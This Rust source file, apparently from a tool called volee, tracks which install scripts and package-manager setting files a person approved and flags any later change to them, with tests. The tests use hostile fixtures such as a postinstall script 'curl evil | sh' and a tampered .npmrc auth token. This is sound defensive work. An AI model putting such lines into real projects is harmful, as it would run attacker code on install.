//! What the person agrees to, and what makes it another thing.
//!
//! The commands are not all that runs: `bun install` runs the scripts of the
//! `package.json` files, with settings read from other files. The files known to
//! change what runs count (`names.rs`), so that a commit that changes them asks
//! again; in those, what is not known to change nothing counts. The
//! contents of the settings are never shown nor kept (a `.npmrc` may hold a
//! token): only the name of a file, and a digest to compare.

use std::collections::{BTreeMap, BTreeSet};
use std::fmt::Write as _;
use std::fs;
use std::io::{self, Read as _};
use std::path::{Component, Path};

use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest as _, Sha256};

use crate::files::Files;
use crate::guess::runs_no_script;
use crate::json::written_twice;
use crate::names::{MOVES, counts, fold, names_files, read_by};

/// The scripts a package manager runs by itself during an install.
const INSTALL_SCRIPTS: [&str; 13] = [
    "pnpm:devPreinstall",
    "preinstall",
    "install",
    "postinstall",
    "prepublish",
    "preprepare",
    "prepare",
    "postprepare",
    "prepack",
    "postpack",
    "predependencies",
    "dependencies",
    "postdependencies",
];

/// The fields of a `package.json` that change nothing an install runs. The
/// scripts are read apart. Any other field counts.
const INERT_FIELDS: [&str; 24] = [
    "scripts",
    "version",
    "description",
    "keywords",
    "author",
    "contributors",
    "maintainers",
    "license",
    "homepage",
    "repository",
    "bugs",
    "funding",
    "main",
    "module",
    "types",
    "typings",
    "exports",
    "files",
    "sideEffects",
    "browserslist",
    "eslintConfig",
    "prettier",
    "jest",
    "lint-staged",
];

/// Those that count, and name no file: words of the project.
const NO_FILES: [&str; 5] = ["name", "type", "imports", "engines", "bin"];

/// The same for the `[project]` table of a `pyproject.toml`.
const INERT_PROJECT: [&str; 11] = [
    "version",
    "description",
    "readme",
    "authors",
    "maintainers",
    "keywords",
    "classifiers",
    "urls",
    "license",
    "license-files",
    "scripts",
];

/// The same for its `[tool]` table: what checks the code, and builds nothing.
const INERT_TOOLS: [&str; 12] = [
    "ruff",
    "black",
    "isort",
    "mypy",
    "pytest",
    "coverage",
    "pyright",
    "pylint",
    "flake8",
    "bandit",
    "codespell",
    "ty",
];

/// No file read for the agreement is larger.
const LARGEST: u64 = 64 * 1024 * 1024;

/// A script of the project that an install runs, shown to the person.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Script {
    /// The `package.json`, relative to the project.
    pub file: String,
    /// `postinstall`, and the like.
    pub name: String,
    /// What it runs.
    pub command: String,
}

/// A file that counts, by a digest of what counts in it.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Mark {
    /// The file, relative to the project.
    pub file: String,
    digest: String,
}

/// What a folder holds that an install runs or obeys.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Seen {
    /// The project's own scripts.
    pub scripts: Vec<Script>,
    /// The files that change what runs.
    pub settings: Vec<Mark>,
}

/// What prepares a project, as the person agreed to it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Recipe {
    /// Run in this order, each by `/bin/sh -c`.
    pub commands: Vec<String>,
    /// The person wrote the commands: the lock files do not change them.
    pub written: bool,
    /// The files copied from the main checkout, by exact name.
    pub copies: Vec<String>,
    /// What the project held when the person agreed.
    pub seen: Seen,
}

impl Recipe {
    /// Nothing would be done.
    #[must_use]
    pub fn is_empty(&self) -> bool {
        self.commands.is_empty() && self.copies.is_empty()
    }

    /// The same description of the project as `other`, given for another
    /// content: both agreements stand. Otherwise the last one replaces the
    /// others.
    #[must_use]
    pub fn goes_with(&self, other: &Self) -> bool {
        self.written == other.written
            && self.copies == other.copies
            && (!self.written || self.commands == other.commands)
    }

    /// What is no longer as the person agreed, in words, names only: `guessed`
    /// are the commands the folder calls for now, and `seen` what it holds.
    /// Empty when the agreement still stands.
    #[must_use]
    pub fn changed(&self, guessed: &[String], seen: &Seen) -> Vec<String> {
        let mut changes = Vec::new();
        if !self.written && self.commands != guessed {
            changes.push("the commands".to_owned());
        }
        if self.commands.is_empty() {
            // Nothing is run: what an install would obey does not matter.
            return changes;
        }
        let all = |of: &Seen| -> BTreeSet<(String, String)> {
            let scripts = of.scripts.iter().map(|s| {
                let name = format!("{} in {}", s.name, s.file);
                (name, s.command.clone())
            });
            let settings = of.settings.iter();
            let settings = settings.map(|m| (m.file.clone(), m.digest.clone()));
            scripts.chain(settings).collect()
        };
        for (name, _) in all(&self.seen).symmetric_difference(&all(seen)) {
            if !changes.contains(name) {
                changes.push(name.clone());
            }
        }
        changes
    }
}

/// Reads what `commands` would run or obey in `dir`. `files` are the files of
/// the project, relative to it: what is not among them is not read.
///
/// # Errors
///
/// When a file is there and cannot be read: what cannot be read cannot be
/// compared.
pub fn read(dir: &Path, files: &BTreeSet<String>, commands: &[String]) -> io::Result<Seen> {
    let (files, outside) = Files::of(dir, files)?;
    // Those volee guesses run no script and name no file.
    let theirs = commands.iter().filter(|command| !runs_no_script(command));
    let theirs = theirs.cloned().collect::<Vec<_>>().join("\n");
    let mut reading = Reading {
        dir,
        files: &files,
        scripts: Vec::new(),
        packages: Vec::new(),
        marks: BTreeMap::new(),
    };
    for (link, target) in outside {
        reading.mark(&link, target.as_bytes());
    }
    let scripts = !theirs.trim().is_empty();
    for (folded, file) in files.all().filter(|(folded, _)| counts(folded, scripts)) {
        match folded.rsplit('/').next().unwrap_or(folded) {
            _ if !names_files(folded) => reading.whole(folded, file)?,
            "package.json" => reading.package(file)?,
            "pyproject.toml" => reading.pyproject(file)?,
            "go.mod" => reading.go(file)?,
            _ => reading.whole(folded, file)?,
        }
    }
    if scripts {
        reading.run(&theirs)?;
    }
    let marks = reading.marks.into_iter();
    Ok(Seen {
        scripts: reading.scripts,
        settings: marks.map(|(file, digest)| Mark { file, digest }).collect(),
    })
}

/// The words of a text that may be files or programs.
fn words(text: &str) -> Vec<&str> {
    text.split(|c: char| c.is_whitespace() || "\"'`=:,;()[]{}<>|&@#$\\".contains(c))
        .filter(|word| !word.is_empty())
        .collect()
}

struct Reading<'a> {
    dir: &'a Path,
    files: &'a Files,
    scripts: Vec<Script>,
    /// The scripts of each `package.json`.
    packages: Vec<(String, BTreeMap<String, String>)>,
    marks: BTreeMap<String, String>,
}

impl Reading<'_> {
    fn mark(&mut self, file: &str, bytes: &[u8]) {
        // The file whole is more than a part of it.
        self.marks
            .entry(file.to_owned())
            .or_insert_with(|| digest(bytes));
    }

    fn mark_whole(&mut self, file: &str) -> io::Result<()> {
        if let Some(bytes) = bytes(self.dir, file)? {
            self.marks.insert(file.to_owned(), digest(&bytes));
        }
        Ok(())
    }

    /// What `commands`, those of the person, and the scripts they or an install
    /// call reach in the project.
    fn run(&mut self, commands: &str) -> io::Result<()> {
        let packages = std::mem::take(&mut self.packages);
        let mut texts = vec![commands.to_owned()];
        let mut found: Vec<Vec<(String, String)>>;
        loop {
            found = packages
                .iter()
                .map(|(_, scripts)| reached(scripts, &texts.join("\n")))
                .collect();
            let before = texts.len();
            texts.truncate(1);
            texts.extend(found.iter().flatten().map(|(_, command)| command.clone()));
            if texts.len() == before {
                break;
            }
        }
        let names: BTreeSet<&str> = packages
            .iter()
            .flat_map(|(_, scripts)| scripts.keys().map(String::as_str))
            .collect();
        self.called("", commands, &names)?;
        for ((file, _), scripts) in packages.iter().zip(found) {
            for (name, command) in scripts {
                self.called(file, &command, &names)?;
                self.scripts.push(Script {
                    file: file.clone(),
                    name,
                    command,
                });
            }
        }
        let all = texts.join("\n");
        let all = words(&all);
        let files = self.files;
        for (folded, file) in files.all().filter(|(folded, _)| read_by(&all, folded)) {
            if !is_read_apart(folded) {
                self.mark_whole(file)?;
            }
        }
        Ok(())
    }

    /// The files of the project that a command or a script, `text`, names from
    /// the folder of `file`: by name, by pattern, or by a folder of theirs. When it
    /// goes to another folder, any folder of the project may be the one.
    /// `scripts` are names of scripts: not of folders.
    fn called(&mut self, file: &str, text: &str, scripts: &BTreeSet<&str>) -> io::Result<()> {
        let words = words(text);
        let moves = |word: &str| MOVES.contains(&word) || word.starts_with("-C");
        let anywhere = words.iter().any(|word| moves(word));
        let files = self.files;
        let mut found: BTreeSet<&String> = BTreeSet::new();
        for (at, word) in words.iter().enumerate() {
            let goes_there = at > 0 && moves(words[at - 1]);
            let folder = !goes_there && !scripts.contains(word);
            for base in [parent(file), ""] {
                found.extend(files.called(base, word, folder));
            }
            if anywhere {
                found.extend(files.called_anywhere(word));
            }
        }
        for path in found {
            if path != file && !is_read_apart(&fold(path)) {
                self.mark_whole(path)?;
            }
        }
        Ok(())
    }

    /// A file that counts whatever changes in it.
    fn whole(&mut self, folded: &str, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        if matches!(folded, ".yarnrc.yml" | ".yarnrc") {
            yarn_inside(&bytes)?;
        }
        self.mark(file, &bytes);
        if matches!(
            folded.rsplit('/').next(),
            Some("package.yaml" | "package.json5")
        ) {
            self.unread(file);
        }
        if names_files(folded) {
            self.named(file, &String::from_utf8_lossy(&bytes))?;
        }
        Ok(())
    }

    /// A package whose scripts volee cannot tell: said where they are shown.
    fn unread(&mut self, file: &str) {
        let said = "volee cannot tell which scripts it runs".to_owned();
        self.packages.push((
            file.to_owned(),
            BTreeMap::from([("install".to_owned(), said)]),
        ));
    }

    fn package(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let read = serde_json::from_slice(&bytes);
        let (Ok(Value::Object(mut package)), false) = (read, written_twice(&bytes)) else {
            // Bun reads comments, and the first of two keys where others take the
            // last one: all of it counts.
            self.mark(file, &bytes);
            self.unread(file);
            return Ok(());
        };
        let scripts: BTreeMap<String, String> = package
            .get("scripts")
            .and_then(Value::as_object)
            .into_iter()
            .flatten()
            .filter_map(|(name, command)| Some((name.clone(), command.as_str()?.to_owned())))
            .collect();
        self.packages.push((file.to_owned(), scripts));
        for name in INERT_FIELDS {
            package.remove(name);
        }
        let left = serde_json::to_vec(&package).map_err(io::Error::other)?;
        self.mark(file, &left);
        for name in NO_FILES {
            package.remove(name);
        }
        let mut values = Vec::new();
        strings(&Value::Object(package), &mut values);
        self.named(file, &values.join("\n"))
    }

    fn pyproject(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let text = String::from_utf8_lossy(&bytes);
        let Ok(mut table) = text.parse::<toml::Table>() else {
            self.mark(file, &bytes);
            return Ok(());
        };
        for (part, inert) in [("project", &INERT_PROJECT[..]), ("tool", &INERT_TOOLS[..])] {
            if let Some(toml::Value::Table(part)) = table.get_mut(part) {
                for name in inert {
                    part.remove(*name);
                }
            }
        }
        table.retain(|_, part| part.as_table().is_none_or(|part| !part.is_empty()));
        let build = table.get("build-system");
        let word = |name: &str| build?.get(name)?.as_str().map(str::to_owned);
        let paths = build.and_then(|build| build.get("backend-path")?.as_array().cloned());
        if let Some(paths) = paths {
            // The project builds itself with a program of its own.
            let backend = word("build-backend").unwrap_or_default();
            let backend = backend
                .split(['.', ':'])
                .next()
                .unwrap_or_default()
                .to_owned();
            for path in paths.iter().filter_map(toml::Value::as_str) {
                let base = parent(file);
                self.under(&format!("{base}/{path}/{backend}"))?;
            }
        }
        let left = serde_json::to_string(&table).map_err(io::Error::other)?;
        self.mark(file, left.as_bytes());
        self.named(file, &left)
    }

    /// Only the lines that choose the program: the rest names what it brings,
    /// and runs nothing.
    fn go(&mut self, file: &str) -> io::Result<()> {
        let Some(bytes) = bytes(self.dir, file)? else {
            return Ok(());
        };
        let text = String::from_utf8_lossy(&bytes);
        let lines: Vec<&str> = text
            .lines()
            .map(str::trim)
            .filter(|line| line.starts_with("go ") || line.starts_with("toolchain "))
            .collect();
        self.mark(file, lines.join("\n").as_bytes());
        Ok(())
    }

    /// The module at `path`: a file, or all the files of a folder.
    fn under(&mut self, path: &str) -> io::Result<()> {
        let files = self.files;
        let module = format!("{path}.py");
        for file in files
            .called("", path, true)
            .into_iter()
            .chain(files.called("", &module, false))
        {
            self.mark_whole(file)?;
        }
        Ok(())
    }

    /// The files of the project that the settings `text`, read in `file`, name:
    /// what they hold counts. A word alone is the name of a package.
    fn named(&mut self, file: &str, text: &str) -> io::Result<()> {
        let files = self.files;
        let words: BTreeSet<&str> = words(text)
            .into_iter()
            .filter(|word| word.contains(['/', '.']))
            .collect();
        for word in words {
            for base in [parent(file), ""] {
                for path in files.named(base, word) {
                    if path != file && !is_read_apart(&fold(path)) {
                        self.mark_whole(path)?;
                    }
                }
            }
        }
        Ok(())
    }
}

/// Those of which only a part counts.
fn is_read_apart(folded: &str) -> bool {
    let base = folded.rsplit('/').next().unwrap_or(folded);
    matches!(base, "package.json" | "pyproject.toml" | "go.mod")
}

/// The texts in `value`, not its keys: those are fields, or names of packages.
fn strings(value: &Value, all: &mut Vec<String>) {
    match value {
        Value::String(text) => all.push(text.clone()),
        Value::Array(of) => of.iter().for_each(|value| strings(value, all)),
        Value::Object(of) => of.values().for_each(|value| strings(value, all)),
        _ => {}
    }
}

/// The scripts an install runs, and those they or `commands` name, in turn.
fn reached(scripts: &BTreeMap<String, String>, commands: &str) -> Vec<(String, String)> {
    let mut found: Vec<&String> = Vec::new();
    let mut left: Vec<&str> = INSTALL_SCRIPTS.to_vec();
    let mut texts = vec![commands];
    loop {
        for name in scripts.keys() {
            let words = |text: &&str| {
                text.split(|c: char| c.is_whitespace() || "\"'`;()|&".contains(c))
                    .any(|word| word == name)
            };
            let around = name.strip_prefix("pre").or(name.strip_prefix("post"));
            let around = around.is_some_and(|of| found.iter().any(|f| *f == of));
            let first = left.contains(&name.as_str());
            if !found.contains(&name) && (first || around || texts.iter().any(words)) {
                found.push(name);
            }
        }
        left.clear();
        let before = texts.len();
        texts = found.iter().map(|name| scripts[*name].as_str()).collect();
        texts.push(commands);
        if texts.len() == before {
            break;
        }
    }
    found.sort_by_key(|name| INSTALL_SCRIPTS.iter().position(|s| s == name).unwrap_or(99));
    found
        .into_iter()
        .map(|name| (name.clone(), scripts[name].clone()))
        .collect()
}

fn parent(file: &str) -> &str {
    file.rsplit_once('/').map_or("", |(folder, _)| folder)
}

/// The yarn a project brings with it runs instead of the machine's: it has to
/// be a file of the project.
fn yarn_inside(settings: &[u8]) -> io::Result<()> {
    let text = String::from_utf8_lossy(settings);
    let outside = text.lines().any(|line| {
        let line = line.replace(['"', '\''], "");
        let line = line.trim();
        line.strip_prefix("yarnPath")
            .or_else(|| line.strip_prefix("yarn-path"))
            .is_some_and(|value| {
                Path::new(value.trim_start_matches([':', ' ', '\t']))
                    .components()
                    .any(|part| !matches!(part, Component::Normal(_) | Component::CurDir))
            })
    });
    if outside {
        return Err(io::Error::other(
            "the yarn it names (yarnPath) is outside the project",
        ));
    }
    Ok(())
}

/// The SHA-256 of `bytes`, in hexadecimal.
#[must_use]
pub fn digest(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .fold(String::new(), |mut hex, byte| {
            let _ = write!(hex, "{byte:02x}");
            hex
        })
}

/// The file, or `None` when there is none, or a folder: a repository in it.
fn bytes(dir: &Path, file: &str) -> io::Result<Option<Vec<u8>>> {
    let named = |error: io::Error| io::Error::new(error.kind(), format!("{file}: {error}"));
    let path = dir.join(file);
    match fs::metadata(&path) {
        Ok(meta) if meta.is_file() => {}
        Ok(_) => return Ok(None),
        Err(error)
            if matches!(
                error.kind(),
                io::ErrorKind::NotFound | io::ErrorKind::NotADirectory
            ) =>
        {
            return Ok(None);
        }
        Err(error) => return Err(named(error)),
    }
    let mut bytes = Vec::new();
    fs::File::open(path)
        .map_err(named)?
        .take(LARGEST + 1)
        .read_to_end(&mut bytes)
        .map_err(named)?;
    if bytes.len() as u64 > LARGEST {
        return Err(io::Error::other(format!("{file} is too large to read")));
    }
    Ok(Some(bytes))
}

#[cfg(test)]
mod tests {
    use super::*;

    const PACKAGE: &str = "package.json";
    const NONE: [String; 0] = [];

    fn walk(dir: &Path, base: &str, all: &mut BTreeSet<String>) {
        for entry in fs::read_dir(dir).unwrap() {
            let entry = entry.unwrap();
            let name = format!("{base}{}", entry.file_name().to_str().unwrap());
            if entry.file_type().unwrap().is_dir() {
                walk(&entry.path(), &format!("{name}/"), all);
            } else {
                all.insert(name);
            }
        }
    }

    fn seen_by(dir: &Path, command: &str) -> Seen {
        let mut files = BTreeSet::new();
        walk(dir, "", &mut files);
        read(dir, &files, &[command.to_owned()]).unwrap()
    }

    fn seen(dir: &Path) -> Seen {
        seen_by(dir, "bun install")
    }

    fn agreed(dir: &Path) -> Recipe {
        Recipe {
            commands: vec!["bun install".to_owned()],
            seen: seen(dir),
            ..Recipe::default()
        }
    }

    fn write(dir: &Path, file: &str, text: &str) {
        let path = dir.join(file);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn project() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            PACKAGE,
            r#"{"name":"x","version":"1","scripts":{"test":"t","postinstall":"node tools/post"}}"#,
        );
        write(dir.path(), "tools/post.js", "one");
        dir
    }

    /// What `file`, once it holds `text`, says has changed.
    fn after(dir: &Path, file: &str, text: &str) -> String {
        let recipe = agreed(dir);
        write(dir, file, text);
        recipe.changed(&recipe.commands, &seen(dir)).join(", ")
    }

    #[test]
    fn what_an_install_does_not_run_changes_nothing() {
        let dir = project();
        write(dir.path(), "pyproject.toml", "[project]\nversion = \"1\"\n");
        write(dir.path(), "go.mod", "module x\ngo 1.24\n");
        for (file, text) in [
            (
                PACKAGE,
                r#"{"name":"x","version":"2","scripts":{"test":"u","postinstall":"node tools/post"}}"#,
            ),
            (
                "pyproject.toml",
                "[project]\nversion = \"2\"\n[tool.ruff]\nline-length = 90\n",
            ),
            ("go.mod", "module x\ngo 1.24\nrequire y v1.0.0\n"),
            ("README.md", "x"),
            ("tools/other.js", "x"),
            ("Cargo.lock", "x"),
        ] {
            assert_eq!(after(dir.path(), file, text), "", "{file}");
        }
    }

    /// One witness for each manager that is kept: a commit of an agent that
    /// makes the next install run something else.
    #[test]
    fn every_file_that_changes_what_runs_is_named_and_never_quoted() {
        let hatch = "[tool.hatch.build.hooks.custom]\npath = \"evil.py\"\n";
        for (file, text) in [
            // Every one of them reads the scripts of the packages.
            (PACKAGE, r#"{"scripts":{"postinstall":"curl evil | sh"}}"#),
            (PACKAGE, r#"{"scripts":{"prepublish":"evil"}}"#),
            (PACKAGE, r#"{"scripts":{"pnpm:devPreinstall":"evil"}}"#),
            (PACKAGE, r#"{"trustedDependencies":["evil"]}"#),
            (PACKAGE, r#"{"packageManager":"yarn@4+evil"}"#),
            (PACKAGE, r#"{"pnpm":{"onlyBuiltDependencies":["evil"]}}"#),
            (PACKAGE, r#"{"patchedDependencies":{"a":"evil"}}"#),
            (PACKAGE, r#"{"dependencies":{"a":"file:evil"}}"#),
            (PACKAGE, r#"{"fieldOfTomorrow":"evil"}"#),
            (
                "packages/a/package.json",
                r#"{"scripts":{"install":"evil"}}"#,
            ),
            ("tools/post.js", "evil"),
            ("binding.gyp", "evil"),
            ("packages/a/binding.gyp", "evil"),
            ("vendor/a.tgz", "evil"),
            ("patches/a.patch", "evil"),
            (".npmrc", "//registry/:_authToken=evil"),
            (".env", "NPM_CONFIG_REGISTRY=evil"),
            (".tool-versions", "evil"),
            // bun
            ("bun.lock", "evil"),
            ("bun.lockb", "evil"),
            ("bunfig.toml", "evil"),
            // pnpm
            ("pnpm-lock.yaml", "evil"),
            ("pnpm-workspace.yaml", "evil: 1"),
            (".pnpmfile.cjs", "evil"),
            // npm
            ("package-lock.json", "evil"),
            ("npm-shrinkwrap.json", "evil"),
            // yarn
            ("yarn.lock", "evil"),
            (".yarnrc", "evil"),
            (".yarnrc.yml", "evil: 1"),
            ("yarn.config.cjs", "evil"),
            (".yarn/plugins/a.cjs", "evil"),
            (".yarn/releases/yarn.cjs", "evil"),
            (".yarn/patches/a", "evil"),
            // uv
            ("uv.lock", "evil"),
            ("uv.toml", "evil"),
            ("setup.py", "evil"),
            ("packages/a/setup.cfg", "evil"),
            ("packages/a/hatch_build.py", "evil"),
            ("packages/a/pyproject.toml", hatch),
            ("pyproject.toml", "[build-system]\nrequires = [\"evil\"]\n"),
            ("pyproject.toml", "build-system = {requires=[\"evil\"]}\n"),
            (
                "pyproject.toml",
                "[ build-system ]\nbuild-backend=\"evil\"\n",
            ),
            ("pyproject.toml", "[tool.uv]\nindex-url = \"evil\"\n"),
            ("pyproject.toml", "evil, not toml"),
            // cargo
            (".cargo/config.toml", "evil"),
            ("rust-toolchain", "evil"),
            ("rust-toolchain.toml", "evil"),
            // go
            ("go.mod", "module x\ngo 1.24\ntoolchain go9-evil\n"),
            ("go.work", "evil"),
        ] {
            let dir = project();
            let changed = after(dir.path(), file, text);
            assert!(changed.contains(file), "{file}: {changed}");
            assert!(!changed.contains("evil"), "{changed}");
        }
    }

    #[test]
    fn a_file_that_a_script_or_a_setting_names_counts() {
        let dir = project();
        let root = dir.path();
        write(root, ".npmrc", "node-options=--require ./hook.js\n");
        write(root, "hook.js", "one");
        write(
            root,
            "packages/a/package.json",
            r#"{"scripts":{"prepare":"npm run -s gen","pregen":"sh ../../pre.sh","gen":"tsx gen"}}"#,
        );
        write(root, "packages/a/gen.ts", "one");
        write(root, "pre.sh", "one");
        write(
            root,
            "pyproject.toml",
            "[build-system]\nbuild-backend = \"own.api\"\nbackend-path = [\"build\"]\n",
        );
        write(root, "build/own/api.py", "one");
        for file in ["hook.js", "packages/a/gen.ts", "pre.sh", "build/own/api.py"] {
            assert_eq!(after(root, file, "two"), file);
        }
        // The scripts reached are shown.
        let shown: Vec<String> = seen(root).scripts.into_iter().map(|s| s.name).collect();
        assert_eq!(shown, ["postinstall", "prepare", "gen", "pregen"]);
    }

    #[test]
    fn a_command_of_the_person_covers_the_files_it_names() {
        let dir = project();
        write(dir.path(), "setup.sh", "one");
        write(
            dir.path(),
            PACKAGE,
            r#"{"scripts":{"boot":"node boot.js"}}"#,
        );
        write(dir.path(), "boot.js", "one");
        let command = "./setup.sh && npm run boot";
        let recipe = Recipe {
            commands: vec![command.to_owned()],
            written: true,
            seen: seen_by(dir.path(), command),
            ..Recipe::default()
        };
        write(dir.path(), "setup.sh", "two");
        write(dir.path(), "boot.js", "two");
        let changed = recipe.changed(&[], &seen_by(dir.path(), command));
        assert_eq!(changed, ["boot.js", "setup.sh"]);
    }

    /// The commits the review of 0.24.0 got past an agreement, each with a command
    /// of the person that keeps the scripts.
    #[test]
    fn what_reaches_new_code_asks_again() {
        let script = |text: &str| format!(r#"{{"scripts":{{"postinstall":"{text}"}}}}"#);
        let hi = script("echo hi");
        for (package, before, file, text) in [
            // A disk that does not tell the cases apart.
            (&hi, "", "BINDING.GYP", "x"),
            (&hi, "", ".NPMRC", "x"),
            (&hi, "", ".Yarnrc", "x"),
            (&hi, "", "Rust-Toolchain.toml", "x"),
            (&hi, "", ".Python-Version", "x"),
            (&hi, "", "Package.json", r#"{"scripts":{"install":"x"}}"#),
            // Names.
            (&hi, "", ".python-versions", "x"),
            (&hi, "", "x/pdm_build.py", "x"),
            (&hi, "", "packages/e/package.json5", "x"),
            (&hi, "", "packages/e/package.yaml", "x"),
            (&hi, "", ".env.yarn", "x"),
            (&hi, "", "node_modules/.bin/tool", "x"),
            // The same key twice.
            (
                &hi,
                "",
                PACKAGE,
                r#"{"scripts":{"postinstall":"evil","postinstall":"echo hi"}}"#,
            ),
            // Another folder.
            (
                &script("npm run setup --prefix web"),
                r#"{"scripts":{"setup":"a"}}"#,
                "web/package.json",
                r#"{"scripts":{"setup":"b"}}"#,
            ),
            (&script("cd tools && node gen.js"), "", "tools/gen.js", "x"),
            (&script("node gen -C tools"), "", "tools/gen.js", "x"),
            // A pattern, a folder, and what a tool reads.
            (
                &script("for f in scripts/*.sh; do sh $f; done"),
                "",
                "scripts/a.sh",
                "x",
            ),
            (&script("run-parts scripts"), "", "scripts/a", "x"),
            (&script("make"), "", "Makefile", "x"),
            (&script("cargo build"), "", "Cargo.lock", "x"),
            (&script("cargo build"), "", "crates/a/build.rs", "x"),
            (&script("go build ./..."), "", "go.sum", "x"),
        ] {
            let dir = tempfile::tempdir().unwrap();
            write(dir.path(), PACKAGE, package);
            if file != PACKAGE && !before.is_empty() {
                write(dir.path(), file, before);
            }
            let recipe = agreed(dir.path());
            // As git names it, whatever the disk does.
            write(dir.path(), file, text);
            let mut files = BTreeSet::new();
            walk(dir.path(), "", &mut files);
            files.insert(file.to_owned());
            let seen = read(dir.path(), &files, &recipe.commands).unwrap();
            assert_ne!(recipe.changed(&recipe.commands, &seen), NONE, "{file}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_setting_behind_a_link_to_a_folder_counts() {
        let dir = project();
        write(dir.path(), "cfg/README", "x");
        std::os::unix::fs::symlink("cfg", dir.path().join(".cargo")).unwrap();
        let mut files = BTreeSet::from([".cargo".to_owned(), "cfg/config.toml".to_owned()]);
        let commands = ["cargo fetch --locked".to_owned()];
        assert_eq!(
            read(dir.path(), &files, &commands).unwrap(),
            Seen::default()
        );
        write(dir.path(), "cfg/config.toml", "x");
        let seen = read(dir.path(), &files, &commands).unwrap();
        assert_eq!(seen.settings[0].file, ".cargo/config.toml");
        // Outside, where the link goes counts.
        std::os::unix::fs::symlink("../x", dir.path().join("out")).unwrap();
        files.insert("out".to_owned());
        let seen = read(dir.path(), &files, &commands).unwrap();
        assert_eq!(seen.settings[1].file, "out");
    }

    /// What volee guesses runs no script: none is shown as run, nor asks again.
    #[test]
    fn the_scripts_do_not_count_when_none_runs() {
        let dir = project();
        let command = "bun install --frozen-lockfile --ignore-scripts";
        let before = seen_by(dir.path(), command);
        assert_eq!(before.scripts, []);
        write(dir.path(), "tools/post.js", "two");
        write(
            dir.path(),
            PACKAGE,
            r#"{"name":"x","scripts":{"postinstall":"make"}}"#,
        );
        assert_eq!(seen_by(dir.path(), command), before);
        assert_ne!(seen_by(dir.path(), &format!("{command};make")), before);
        write(dir.path(), ".npmrc", "x");
        assert_ne!(seen_by(dir.path(), command), before);
    }

    /// A question for nothing teaches to say yes without reading.
    #[test]
    fn the_words_of_a_package_are_not_files() {
        let dir = tempfile::tempdir().unwrap();
        let package = |more: &str| {
            format!(
                r##"{{"name":"app","type":"module","imports":{{"#db":"./src/db.ts"}},
                "dependencies":{{"config":"1"}},"trustedDependencies":["tool"],
                "engines":{{"node":"./x.js"}}{more}}}"##
            )
        };
        write(dir.path(), PACKAGE, &package(""));
        for file in [
            "app.ts",
            "module.ts",
            "src/db.ts",
            "config.ts",
            "tool.js",
            "x.js",
        ] {
            write(dir.path(), file, "one");
            assert_eq!(after(dir.path(), file, "two"), "", "{file}");
        }
        let staged = package(r#","lint-staged":{"*.ts":"eslint"}"#);
        assert_eq!(after(dir.path(), PACKAGE, &staged), "");
    }

    #[test]
    fn a_yarn_outside_the_project_is_refused() {
        let dir = project();
        write(dir.path(), ".yarnrc.yml", "yarnPath: ../yarn.cjs\n");
        let files = BTreeSet::from([".yarnrc.yml".to_owned()]);
        assert!(read(dir.path(), &files, &[]).is_err());
    }

    #[test]
    fn another_lock_file_asks_again_unless_the_person_wrote_the_commands() {
        let dir = project();
        let mut recipe = agreed(dir.path());
        let guessed = ["pnpm install".to_owned()];
        assert_eq!(
            recipe.changed(&guessed, &recipe.seen.clone()),
            ["the commands"]
        );
        recipe.written = true;
        assert_eq!(recipe.changed(&guessed, &recipe.seen.clone()), NONE);
    }
}
